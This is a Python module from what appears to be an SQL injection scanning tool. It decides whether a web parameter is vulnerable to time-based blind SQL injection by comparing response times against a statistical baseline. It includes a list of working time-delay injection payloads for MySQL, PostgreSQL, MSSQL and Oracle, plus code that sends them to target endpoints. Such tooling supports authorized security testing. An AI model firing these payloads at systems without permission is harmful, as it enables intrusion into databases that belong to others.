"""Statistical time-based SQLi detection — beats sqlmap's naive single-request check.

Algorithm:
  1. Measure baseline: N_BASELINE requests, compute mean + stdev
  2. Send delay payload: N_TEST requests, compute mean
  3. Vulnerable if: delay_mean > baseline_mean + (SIGMA * stdev) + expected_delay*0.7
  4. Jitter-resilient: uses Z-score, rejects outliers via IQR trim
"""

import time
import statistics
from typing import Tuple, Optional, Dict

from ..core.requester import Requester
from ..core.injector import InjectionPoint, Injector

N_BASELINE = 5   # baseline measurements
N_TEST     = 3   # test measurements per payload
SIGMA      = 3   # standard deviations above baseline to flag
MIN_DELAY  = 4   # minimum injected delay in seconds


# ── DBMS time payloads ─────────────────────────────────────────────────────────

def _time_payloads(delay: int) -> list:
    return [
        # MySQL
        {"payload": f"' AND SLEEP({delay})-- -",            "dbms": "mysql"},
        {"payload": f'" AND SLEEP({delay})-- -',             "dbms": "mysql"},
        {"payload": f"') AND SLEEP({delay})-- -",            "dbms": "mysql"},
        {"payload": f" AND SLEEP({delay})-- -",              "dbms": "mysql"},
        {"payload": f" OR SLEEP({delay})-- -",               "dbms": "mysql"},
        {"payload": f"1 AND SLEEP({delay})-- -",             "dbms": "mysql"},
        # PostgreSQL
        {"payload": f"' AND (SELECT pg_sleep({delay}))-- -", "dbms": "postgresql"},
        {"payload": f"'||pg_sleep({delay})-- -",             "dbms": "postgresql"},
        {"payload": f" AND (SELECT pg_sleep({delay}))-- -",  "dbms": "postgresql"},
        # MSSQL
        {"payload": f"'; WAITFOR DELAY '0:0:{delay}'-- -",   "dbms": "mssql"},
        {"payload": f"; WAITFOR DELAY '0:0:{delay}'-- -",    "dbms": "mssql"},
        {"payload": f" WAITFOR DELAY '0:0:{delay}'-- -",     "dbms": "mssql"},
        # Oracle
        {"payload": f"' AND 1=DBMS_PIPE.RECEIVE_MESSAGE(CHR(65),{delay})-- -", "dbms": "oracle"},
        {"payload": f" AND 1=DBMS_PIPE.RECEIVE_MESSAGE(CHR(65),{delay})-- -",  "dbms": "oracle"},
    ]


class StatisticalTimeDetector:
    """Statistically-robust time-based blind SQLi detector."""

    def __init__(self, requester: Requester, injector: Injector,
                 target_dbms: str = None, verbose: int = 1):
        self.requester = requester
        self.injector = injector
        self.target_dbms = target_dbms
        self.verbose = verbose

    # ── public ────────────────────────────────────────────────────────────────

    def detect(self, point: InjectionPoint) -> Optional[Dict]:
        """
        Run statistical time-based detection on a single injection point.
        Returns finding dict on success, None otherwise.
        """
        baseline_times = self._measure_baseline(point)
        if len(baseline_times) < 2:
            return None

        base_mean  = statistics.mean(baseline_times)
        base_stdev = statistics.stdev(baseline_times) if len(baseline_times) > 1 else 0.5
        # Floor stdev so high-speed targets don't produce absurdly tight bands
        base_stdev = max(base_stdev, 0.3)

        if self.verbose >= 2:
            print(f"  [time] baseline mean={base_mean:.2f}s stdev={base_stdev:.2f}s")

        for p in _time_payloads(MIN_DELAY):
            if self.target_dbms and p['dbms'] != self.target_dbms:
                continue

            result = self._test_payload(point, p['payload'], base_mean,
                                         base_stdev, MIN_DELAY)
            if result:
                return {
                    'payload':       p['payload'],
                    'dbms':          p['dbms'],
                    'baseline_mean': base_mean,
                    'baseline_stdev': base_stdev,
                    'measured_mean': result['measured_mean'],
                    'z_score':       result['z_score'],
                    'confident':     result['z_score'] > SIGMA + 1,
                }
        return None

    # ── internal ──────────────────────────────────────────────────────────────

    def _measure_baseline(self, point: InjectionPoint) -> list:
        """Send N_BASELINE benign requests, return trimmed response times."""
        times = []
        # Benign payload: just the original value
        req = self.injector.build_request(point, point.original_value, replace=True)
        for _ in range(N_BASELINE):
            _, t = self.requester.request(req['method'], req['url'],
                                           req['data'], req['headers'], req['cookies'])
            if t > 0:
                times.append(t)
        return _iqr_trim(times)

    def _test_payload(self, point: InjectionPoint, payload: str,
                      base_mean: float, base_stdev: float,
                      expected_delay: int) -> Optional[Dict]:
        """
        Send N_TEST requests with delay payload.
        Returns stats dict if z_score exceeds threshold, else None.
        """
        times = []
        req = self.injector.build_request(point, payload, replace=False)
        for _ in range(N_TEST):
            _, t = self.requester.request(req['method'], req['url'],
                                           req['data'], req['headers'], req['cookies'])
            if t > 0:
                times.append(t)

        if not times:
            return None

        measured = statistics.mean(times)
        z = (measured - base_mean) / base_stdev

        threshold_met = (
            z >= SIGMA and
            measured >= base_mean + (expected_delay * 0.7)
        )

        if self.verbose >= 2:
            print(f"  [time] payload mean={measured:.2f}s z={z:.1f} "
                  f"threshold={'HIT' if threshold_met else 'miss'}")

        if threshold_met:
            return {'measured_mean': measured, 'z_score': z}
        return None


def _iqr_trim(data: list) -> list:
    """Remove outliers beyond 1.5*IQR (Tukey fences)."""
    if len(data) < 4:
        return data
    data = sorted(data)
    q1 = statistics.median(data[:len(data) // 2])
    q3 = statistics.median(data[len(data) // 2:])
    iqr = q3 - q1
    lo, hi = q1 - 1.5 * iqr, q3 + 1.5 * iqr
    trimmed = [x for x in data if lo <= x <= hi]
    return trimmed if trimmed else data
